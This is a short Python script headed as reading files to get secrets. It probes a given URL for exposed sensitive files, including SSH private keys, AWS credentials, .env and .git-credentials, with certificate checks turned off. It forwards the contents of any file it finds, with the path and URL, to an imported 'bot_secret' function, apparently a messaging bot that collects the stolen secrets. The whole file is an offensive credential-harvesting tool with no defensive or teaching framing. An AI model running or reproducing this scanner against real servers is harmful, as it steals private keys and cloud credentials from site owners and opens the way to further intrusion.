

#read files to get secrets

import requests

from  bot import  bot_secret


def exposed_dir( url ):

 list_files = [

'/.ssh/id_rsa',
'/.ssh/authorized_keys',
'/.ssh/id_ed25519',
'/.aws/credentials',
'/.env',
'/.git-credentials',

]


 for lf in list_files:
  try:

    r = requests.get(url + lf, verify=False, timeout=5)
    if r.status_code == 200:
      msg_info  = f"SECRET FOUND  {lf} , IN URL -> ::  {url}"
      bot_secret(f'{r.text} {msg_info}')



  except Exception as e:
    print(f"ERR {lf}: {e}")
